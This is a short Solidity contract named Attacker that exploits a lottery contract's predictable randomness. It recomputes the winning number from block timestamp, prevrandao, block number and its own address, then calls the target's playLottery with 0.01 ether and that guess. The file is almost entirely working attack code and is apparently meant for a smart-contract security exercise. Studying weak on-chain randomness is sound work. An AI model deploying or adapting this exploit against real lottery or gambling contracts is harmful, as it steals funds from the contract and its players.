// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface ITarget {
    function playLottery(uint256 guess) external payable;
}

contract Attacker {

    ITarget victim;

    function attack(address target) external payable {
        victim = ITarget(target);

        // Generate winning number using blockchain data
        uint256 winningNumber = uint256(keccak256(abi.encodePacked(
            block.timestamp,
            block.prevrandao, // Updated from block.difficulty 
            block.number,
            address(this)
        ))) % 100;

        victim.playLottery{value:0.01 ether}(winningNumber);

    }
    receive() external payable { }
}